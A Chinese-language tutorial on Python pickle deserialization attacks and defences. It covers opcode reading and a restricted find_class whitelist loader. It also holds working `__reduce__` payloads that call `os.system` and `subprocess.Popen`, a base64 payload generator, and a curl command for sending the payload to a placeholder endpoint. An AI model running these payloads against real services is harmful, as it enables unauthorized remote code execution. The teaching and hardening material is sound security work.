反序列化
========================================

本节导学
----------------------------------------
学完这一节，你能读懂一段 pickle 字节流的操作码，能写一个只做回连的 ``__reduce__`` 载荷，也能把一次反序列化入口改造成"只允许安全类型"的受限加载器。
前置知识：Python 对象与魔术方法（``__reduce__``、``__setstate__``）、base64 与字节流的基本处理。
工作中它出现在：审计用 ``pickle.loads`` 接收外部数据的地方、看缓存与消息队列里的对象、判断某个 Cookie 或文件为什么能执行代码。

原理
----------------------------------------
pickle 的目标是"把对象原样还原"。类比搬家：它不是把家具拍照记录尺寸，而是记下"去原来那家店、用同样的型号再买一件"。所以反序列化时会去导入模块、找到同名对象、按参数调用它——还原动作本身就包含"调用"。

因果链：反序列化需要按名字找可调用对象 → 找对象的过程是 ``import`` 加 ``getattr`` → 对象可用参数调用 → 只要让"可调用对象"是一个会执行命令的函数（如 ``subprocess.Popen``、``os.system``），反序列化就等于执行代码。``pickle`` 在还原时优先使用 ``__reduce__``，这就是最顺手的入口。

分类与判断
----------------------------------------
按入口分，判据是谁调用了 ``loads``。
- 网络入口：base64、Cookie、消息体里带 ``pickle`` 数据
- 存储入口：缓存后端、Session 文件、``shelve`` 数据库
- 半可信入口：内部服务之间的 RPC、任务队列的载荷

按要求的能力分，判据是能不能调用。
- 只还原数据：``pickle.loads``，能调任意类即能执行
- 只做回连：``__reduce__`` 返回一个会发请求的函数，用来验证入口
- 只在本地执行：利用目标已有类去读文件、写文件、反弹 shell

按协议分，判据是文件头。
- 协议 0：ASCII，以 ``(`` 或 ``c`` 开头，肉眼可读
- 协议 1 与 2：二进制，开头是 ``\x80\x02``
- 协议 3 到 5：``\x80\x03`` 到 ``\x80\x05``，Python 3 常用

前置知识速查
----------------------------------------
- ``pickle.dumps(obj)`` 与 ``pickle.loads(data)`` 互为逆操作
- ``__reduce__`` 返回二元组或更多元的元组，第一项是可调用对象，第二项是参数元组
- ``pickletools.dis(data)`` 把字节流反汇编成可读操作码，排查载荷最快
- 常见操作码：``c`` 全局导入、``(`` 压入标记、``R`` 调用 ``__reduce__``、``.`` 结束
- ``find_class`` 是反序列化时"按名字取对象"的唯一入口，重写它就能做白名单

环境准备
----------------------------------------
- 一个 Python 3 环境，装好 ``pickletools``
- 一个接收 base64 的本地服务，内部调用 ``pickle.loads``
- 一个 DNS 或 HTTP 回连监听，用于无副作用验证
- 一个日志目录，用来观察载荷被反序列化的时间点

第一步：先看清载荷长什么样
----------------------------------------
::

    import pickle, pickletools, subprocess

    class A(object):
        a = 1
        b = 2
        def __reduce__(self):
            return (subprocess.Popen, (('cmd.exe',),))

    data = pickle.dumps(A())
    pickletools.dis(data)

应看到：反汇编里出现 ``c`` 加模块名与函数名、``(`` 压参数、``R`` 执行调用。看懂这三段，就能手改载荷而不依赖生成脚本。

第二步：把执行换成无副作用验证
----------------------------------------
::

    import pickle, os

    class Recon(object):
        def __reduce__(self):
            # 只做一次 DNS 查询，不落任何文件
            return (os.system, ('nslookup TARGET_IP',))

    payload = pickle.dumps(Recon())
    print(payload)

应看到：目标端反序列化后出现一次 DNS 查询记录。判据是"回连"而不是"命令有没有回显"，这样在无回显环境里也能确认入口成立。

第三步：接到真实入口上
----------------------------------------
::

    # 服务端危险写法
    obj = pickle.loads(base64.b64decode(request.args.get("data")))

    # 客户端：先写一个生成脚本 gen.py，内容如下
    import pickle, os, base64
    class R:
        def __reduce__(self):
            return (os.system, ('id',))
    open('payload.txt', 'w').write(base64.b64encode(pickle.dumps(R())).decode())

    # 运行 gen.py 后再发送
    curl --data-urlencode "data@payload.txt" "http://TARGET:PORT/load"

应看到：命令在服务端执行，返回结果出现在服务日志或响应里。若返回 500，先看异常类型——``AttributeError`` 说明类不可用，``UnpicklingError`` 说明数据格式被拒。

第四步：把它改成受限加载器
----------------------------------------
::

    import builtins, io, pickle

    safe_builtins = {'range', 'complex', 'set', 'frozenset', 'slice'}

    class RestrictedUnpickler(pickle.Unpickler):
        def find_class(self, module, name):
            if module == "builtins" and name in safe_builtins:
                return getattr(builtins, name)
            raise pickle.UnpicklingError("global '%s.%s' is forbidden" % (module, name))

    def restricted_loads(s):
        return RestrictedUnpickler(io.BytesIO(s)).load()

应看到：用同一个载荷调用 ``restricted_loads`` 时抛 ``UnpicklingError``；用合法数据（如 ``range(5)``）则正常还原。这就是最小可用白名单。

第五步：其他序列化库的对照
----------------------------------------
- ``PyYAML``：``yaml.load`` 会按标签实例化任意类，``yaml.safe_load`` 只解析基础类型
- ``marshal``：只用于 pyc，不保证跨版本兼容，但仍然能还原代码对象
- ``shelve``：底层就是 pickle，读写都可能触发反序列化
- ``json``：不执行代码，是这几者里唯一可以放心接收外部数据的

应看到：把 ``yaml.load`` 换成 ``safe_load`` 后，带 ``!!python/object/apply`` 标签的输入被拒。这是同一类问题的通用修复思路。

验证与判读
----------------------------------------
- 成功：回连出现、命令有回显、或目标进程出现新文件，三者都是硬证据
- 只有 500：多半是载荷格式或类不可用，用 ``pickletools.dis`` 对照
- 有回连无回显：说明执行了但没有输出通道，改用写文件或反向连接
- 失败时先查三件事：入口是否真的调用 ``loads``、数据是否被 base64 或压缩包裹、目标是否有可用模块

常见坑
----------------------------------------
- 现象：本地能打、线上不行。原因：线上用 ``restricted_loads`` 或换了 JSON。
- 现象：``ModuleNotFoundError``。原因：``__reduce__`` 里引用的模块目标没有。
- 现象：载荷被截断。原因：URL 或 Cookie 里有 ``+``、``/``、``=``，需要 URL 编码。
- 现象：协议不兼容。原因：Python 2 与 3 的默认协议不同，显式指定 ``protocol=2``。
- 现象：``shelve`` 打不开。原因：dbm 后端不一致，换 ``dbm.gnu`` 或统一环境。

练习
----------------------------------------
1. 用 ``pickletools.dis`` 读出官方示例载荷的操作码序列，逐条解释
2. 写一个只做 DNS 查询的 ``__reduce__``，在本地服务上验证
3. 给 ``RestrictedUnpickler`` 加一条"允许 ``datetime`` 模块"的规则，并说明风险
4. 对比 ``yaml.load`` 与 ``yaml.safe_load`` 对同一份输入的行为
5. 组合题：入口只接受 gzip 压缩后的 base64，写出完整载荷链路并说明每一步

小结
----------------------------------------
原理：pickle 还原对象时会导入模块并调用 ``__reduce__`` 指定的可调用对象。
判据：外部数据进 ``loads`` + 目标有可用模块，两条齐了就能执行代码。
动作：先用回连验证入口，再换真实命令；修复侧统一走 ``find_class`` 白名单。

参考链接
----------------------------------------
- `pickle 官方文档 <https://docs.python.org/3/library/pickle.html>`_
- `pickle 受限全局对象说明 <https://docs.python.org/3/library/pickle.html#restricting-globals>`_
- `PyYAML 官方文档 <https://pyyaml.org/wiki/PyYAMLDocumentation>`_
- `pickletools 官方文档 <https://docs.python.org/3/library/pickletools.html>`_
